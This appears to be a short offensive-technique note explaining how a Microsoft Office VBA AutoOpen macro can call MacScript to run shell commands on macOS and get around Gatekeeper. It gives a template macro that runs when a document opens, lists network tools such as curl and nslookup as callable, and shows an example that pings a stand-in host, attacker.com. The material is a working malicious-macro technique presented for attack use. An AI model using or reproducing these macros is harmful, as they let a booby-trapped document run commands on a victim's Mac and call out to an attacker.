The function Macscript can be leveraged to execute third party code bypassing Gatekeeper

To execute system binaries:

```
Sub AutoOpen()
  MacScript ("do shell script ""<binary>"" ") 
End Sub 
```

For example, we can call network utilities or programming language interpreters such as:
* ping
* nslookup
* dig
* curl

Note that not all binaries are permitted.
```
Sub AutoOpen() 
   MacScript ("do shell script ""ping -c 1 attacker.com"" ") 
End Sub 
```